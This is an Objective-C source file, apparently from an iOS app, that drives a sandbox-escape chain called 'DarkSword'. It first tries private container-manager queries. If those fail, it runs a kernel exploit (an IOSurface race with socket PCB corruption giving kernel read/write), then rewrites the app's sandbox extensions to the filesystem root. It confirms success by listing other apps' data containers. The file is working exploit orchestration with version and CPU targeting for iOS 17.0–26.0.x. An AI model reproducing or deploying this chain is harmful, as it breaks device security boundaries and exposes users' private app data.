//
//  CorvKernel.m — elige backend y traduce el resultado
//
//  Orden real (el mismo de 3106):
//    1. bad_query / worse_query  — Kernel/MCMQuery.m (usuarios, sin kernel)
//    2. offsets_init()           — tabla por versión (17.0 – 26.0.x)
//    3. kexploit_opa334()        — carrera IOSurface + PCB de socket → kread/kwrite
//    4. proc_self()              — nuestro proc desde el hilo del kernel
//    5. sandbox_escape(proc)     — reescribe las extensiones del sandbox a "/"
//    6. verificación             — abrir .../Data/Application y contar entradas
//
//  El kernel corre en un pthread propio: el port aborta con pthread_exit
//  (CorvKernelAbort) y eso no puede caer sobre un hilo de libdispatch.
//
#import "CorvKernel.h"
#import "CorvKernelAbort.h"
#import "MCMQuery.h"
#import "kexploit/kexploit_opa334.h"
#import "kexploit/kutils.h"
#import "kexploit/machine_info.h"
#import "sandbox_escape.h"

#import <Foundation/Foundation.h>
#import <TargetConditionals.h>
#import <pthread.h>
#import <dirent.h>
#import <sys/sysctl.h>
#import <stdio.h>
#import <string.h>

typedef struct {
    int rc;
} CorvKernelJob;

static volatile int g_running = 0;   // 1 mientras corre la cadena
static volatile int g_live = 0;      // 1 cuando el acceso ya está levantado
static volatile int g_attempted = 0; // 1 en cuanto la cadena tocó el kernel una vez
static int g_status = CORV_KERNEL_OK;
static char g_backend[24] = "\xe2\x80\x94";   // "—"
static char g_diag[768] = "sin ejecutar";
static char g_summary[256] = "";

// MARK: - Lectura del entorno

static uint32_t corv_cpu_family(void) {
    uint32_t family = 0;
    size_t size = sizeof(family);
    if (sysctlbyname("hw.cpufamily", &family, &size, NULL, 0) != 0) return 0;
    return family;
}

static const char *corv_cpu_name(void) {
    switch (corv_cpu_family()) {
        case CPUFAMILY_ARM_HURRICANE:           return "A10";
        case CPUFAMILY_ARM_MONSOON_MISTRAL:     return "A11";
        case CPUFAMILY_ARM_VORTEX_TEMPEST:      return "A12";
        case CPUFAMILY_ARM_LIGHTNING_THUNDER:   return "A13";
        case CPUFAMILY_ARM_FIRESTORM_ICESTORM:  return "A14/M1";
        case CPUFAMILY_ARM_BLIZZARD_AVALANCHE:  return "A15/M2";
        case CPUFAMILY_ARM_EVEREST_SAWTOOTH:    return "A16";
        case CPUFAMILY_ARM_COLL:                return "A17";
        case CPUFAMILY_ARM_TUPAI:               return "A18";
        case CPUFAMILY_ARM_TAHITI:              return "A18 Pro";
        case CPUFAMILY_ARM_DONAN:               return "M4";
        case CPUFAMILY_ARM_TILOS:               return "A19";
        case CPUFAMILY_ARM_THERA:               return "A19 Pro";
        default:                                return "CPU?";
    }
}

static void corv_build_summary(void) {
    char machine[64] = "?";
    size_t size = sizeof(machine);
    sysctlbyname("hw.machine", machine, &size, NULL, 0);

    NSOperatingSystemVersion v = [[NSProcessInfo processInfo] operatingSystemVersion];
    snprintf(g_summary, sizeof(g_summary), "%s · iOS %ld.%ld.%ld · %s",
             machine, (long)v.majorVersion, (long)v.minorVersion,
             (long)v.patchVersion, corv_cpu_name());
}

static BOOL corv_ios_in_table(void) {
    NSOperatingSystemVersion v = [[NSProcessInfo processInfo] operatingSystemVersion];
    if (v.majorVersion < 17) return NO;                 // 16.x no está en la tabla pública
    if (v.majorVersion > 26) return NO;                 // 27+ tampoco
    if (v.majorVersion == 26 && v.minorVersion > 0) return NO;  // 26.1+ fuera
    return YES;
}

static BOOL corv_is_a10_on_17(void) {
    NSOperatingSystemVersion v = [[NSProcessInfo processInfo] operatingSystemVersion];
    return corv_cpu_family() == CPUFAMILY_ARM_HURRICANE && v.majorVersion == 17;
}

static BOOL corv_kernel_offsets_ok(void) {
    if (!corv_ios_in_table()) return NO;
    if (corv_is_a10_on_17()) return NO;
    return YES;
}

int corv_kernel_supported(void) {
#if TARGET_OS_SIMULATOR
    return 0;
#else
    // MCM cubre 26.x (y en la práctica 17–18.x también responde a la SPI).
    if (corv_mcm_available()) return 1;
    return corv_kernel_offsets_ok() ? 1 : 0;
#endif
}

const char *corv_kernel_backend(void) {
    return g_backend;
}

const char *corv_kernel_app_group(void) {
    return corv_mcm_group_name();
}

const char *corv_kernel_hint_path(void) {
    return corv_mcm_lookup_path();
}

const char *corv_kernel_device_summary(void) {
    if (g_summary[0] == '\0') corv_build_summary();
    return g_summary;
}

int corv_kernel_container_count(void) {
    const char *roots[] = {
        "/private/var/mobile/Containers/Data/Application",
        "/var/mobile/Containers/Data/Application"
    };
    int best = -1;
    for (int r = 0; r < 2; r++) {
        DIR *dir = opendir(roots[r]);
        if (!dir) continue;
        int count = 0;
        struct dirent *entry;
        while ((entry = readdir(dir)) != NULL) {
            if (entry->d_name[0] == '.') continue;
            count++;
        }
        closedir(dir);
        if (count > best) best = count;
    }
    return best;
}

// MARK: - Hilo de la cadena DarkSword

static void *corv_kernel_thread(void *arg) {
    CorvKernelJob *job = (CorvKernelJob *)arg;

    @autoreleasepool {
        int rc = kexploit_opa334();
        if (rc == -1) {                 // offsets_init() rechazó esta versión
            job->rc = CORV_KERNEL_ERR_OS;
            return NULL;
        }
        if (rc != 0) {
            job->rc = CORV_KERNEL_ERR_CHAIN;
            return NULL;
        }
        if (corv_kexec_aborting()) {
            job->rc = CORV_KERNEL_ERR_ABORT;
            return NULL;
        }

        uint64_t self = proc_self();
        if (self == 0) {
            job->rc = CORV_KERNEL_ERR_SELF;
            return NULL;
        }

        if (sandbox_escape(self) != 0) {
            job->rc = CORV_KERNEL_ERR_SANDBOX;
            return NULL;
        }

        job->rc = CORV_KERNEL_OK;
    }

    return NULL;
}

/// Devuelve CORV_KERNEL_OK o el error del port. Sólo se llama una vez por proceso.
static int corv_run_kernel_chain(void) {
    corv_kexec_reset();
    // Desde aquí el proceso ya no es virgen: no habrá segunda pasada.
    __atomic_store_n(&g_attempted, 1, __ATOMIC_SEQ_CST);

    CorvKernelJob job = { CORV_KERNEL_ERR_CHAIN };
    pthread_attr_t attr;
    pthread_attr_init(&attr);
    pthread_attr_set_qos_class_np(&attr, QOS_CLASS_USER_INITIATED, 0);

    pthread_t thread;
    int created = pthread_create(&thread, &attr, corv_kernel_thread, &job);
    pthread_attr_destroy(&attr);

    if (created != 0) return CORV_KERNEL_ERR_THREAD;

    pthread_join(thread, NULL);
    int result = job.rc;
    if (corv_kexec_aborting() && result != CORV_KERNEL_OK) {
        result = CORV_KERNEL_ERR_ABORT;
    }
    if (result == CORV_KERNEL_OK) {
        int visible = corv_kernel_container_count();
        if (visible <= 0) result = CORV_KERNEL_ERR_FS;
    }
    return result;
}

// MARK: - API

int corv_kernel_status(void) {
    return g_status;
}

int corv_kernel_escape(void) {
    if (__atomic_load_n(&g_live, __ATOMIC_SEQ_CST)) return CORV_KERNEL_OK;

    // Una segunda pasada sobre un proceso ya tocado por el kexploit puede dejar
    // el kernel inestable: se exige reiniciar la app en vez de reintentar a ciegas.
    // (MCM no marca esta bandera: es repetible sin riesgo.)
    if (__atomic_load_n(&g_attempted, __ATOMIC_SEQ_CST)) {
        g_status = CORV_KERNEL_ERR_RETRY;
        snprintf(g_diag, sizeof(g_diag),
                 "la cadena de kernel ya se ejecutó en este proceso; cierra y abre la app para reintentar");
        return CORV_KERNEL_ERR_RETRY;
    }

    if (__atomic_exchange_n(&g_running, 1, __ATOMIC_SEQ_CST)) {
        return CORV_KERNEL_ERR_BUSY;
    }

    corv_build_summary();

    int result = CORV_KERNEL_OK;

    @autoreleasepool {
        // 1. Usuarios: bad_query → worse_query. No toca el kernel y se puede
        //    repetir sin reiniciar la app.
        int mcm = corv_mcm_escape();
        int visible = corv_kernel_container_count();
        int direct = corv_mcm_target_ready();

        if (mcm == CORV_MCM_OK && (visible > 0 || direct)) {
            snprintf(g_backend, sizeof(g_backend), "%s", corv_mcm_backend());
            result = CORV_KERNEL_OK;
        } else if (mcm == CORV_MCM_OK) {
            // La extensión se consumió pero ni el árbol ni la ruta directa abren.
            result = CORV_KERNEL_ERR_MCM_FS;
        } else {
            result = mcm;
        }

        // 2. Kernel: sólo si el primero no bastó y esta versión está en la tabla.
        if (result != CORV_KERNEL_OK && corv_kernel_offsets_ok()) {
            int kernel = corv_run_kernel_chain();
            if (kernel == CORV_KERNEL_OK) {
                snprintf(g_backend, sizeof(g_backend), "darksword");
                result = CORV_KERNEL_OK;
            } else if (result == CORV_KERNEL_OK || result == CORV_KERNEL_ERR_MCM_FS) {
                // Sin backend usuario, el error que importa es el del kernel.
                result = kernel;
            }
        } else if (result != CORV_KERNEL_OK && corv_is_a10_on_17()) {
            result = CORV_KERNEL_ERR_CPU;
        }
    }

    g_status = result;
    if (result == CORV_KERNEL_OK) {
        __atomic_store_n(&g_live, 1, __ATOMIC_SEQ_CST);
    }

    int shown = corv_kernel_container_count();
    switch (result) {
        case CORV_KERNEL_OK:
            if (shown > 0) {
                snprintf(g_diag, sizeof(g_diag),
                         "%s · %d contenedores visibles", g_backend, shown);
            } else {
                snprintf(g_diag, sizeof(g_diag),
                         "%s · contenedor directo %s", g_backend,
                         corv_mcm_lookup_path());
            }
            break;
        case CORV_KERNEL_ERR_OS:
            snprintf(g_diag, sizeof(g_diag),
                     "la tabla de offsets cubre iOS 17.0 – 26.0.x; en esta versión usa bad_query");
            break;
        case CORV_KERNEL_ERR_CPU:
            snprintf(g_diag, sizeof(g_diag),
                     "A10 + iOS 17: la cadena se cuelga en ese binario, se niega antes de tocarla");
            break;
        case CORV_KERNEL_ERR_BUSY:
            snprintf(g_diag, sizeof(g_diag), "ya hay una ejecución en curso");
            break;
        case CORV_KERNEL_ERR_THREAD:
            snprintf(g_diag, sizeof(g_diag), "no se pudo crear el hilo de la cadena");
            break;
        case CORV_KERNEL_ERR_CHAIN:
            snprintf(g_diag, sizeof(g_diag),
                     "la cadena devolvió fallo (código interno %d)", corv_kexec_state);
            break;
        case CORV_KERNEL_ERR_ABORT:
            snprintf(g_diag, sizeof(g_diag),
                     "abortada dentro del port (código %d); kernel intacto, app viva",
                     corv_kexec_state);
            break;
        case CORV_KERNEL_ERR_SELF:
            snprintf(g_diag, sizeof(g_diag), "proc_self() nulo: la cadena no dejó el PCB usable");
            break;
        case CORV_KERNEL_ERR_SANDBOX:
            snprintf(g_diag, sizeof(g_diag),
                     "sandbox_escape no pudo escribir la prueba en /var/mobile");
            break;
        case CORV_KERNEL_ERR_FS:
            snprintf(g_diag, sizeof(g_diag),
                     "escape sin efecto: Data/Application sigue sin listarse");
            break;
        case CORV_KERNEL_ERR_RETRY:
            snprintf(g_diag, sizeof(g_diag),
                     "la cadena ya se ejecutó en este proceso; cierra y abre la app para reintentar");
            break;
        case CORV_KERNEL_ERR_MCM_LIB:
            snprintf(g_diag, sizeof(g_diag),
                     "acceso: %s", corv_mcm_diagnostic());
            break;
        case CORV_KERNEL_ERR_MCM_SYMS:
        case CORV_KERNEL_ERR_MCM_QUERY:
        case CORV_KERNEL_ERR_MCM_DENIED:
        case CORV_KERNEL_ERR_MCM_TOKEN:
        case CORV_KERNEL_ERR_MCM_CONSUME:
        case CORV_KERNEL_ERR_MCM_FS:
        case CORV_KERNEL_ERR_MCM_GROUP:
        case CORV_KERNEL_ERR_MCM_NOAPI:
            snprintf(g_diag, sizeof(g_diag), "acceso: %s", corv_mcm_diagnostic());
            break;
        default:
            snprintf(g_diag, sizeof(g_diag), "resultado desconocido (%d)", result);
            break;
    }

    // Si el kernel no se usó, la cadena sigue disponible para un reinicio limpio:
    // MCM es repetible, así que no se marca g_attempted en ese camino.
    __atomic_store_n(&g_running, 0, __ATOMIC_SEQ_CST);
    return result;
}

const char *corv_kernel_diagnostic(void) {
    return g_diag;
}
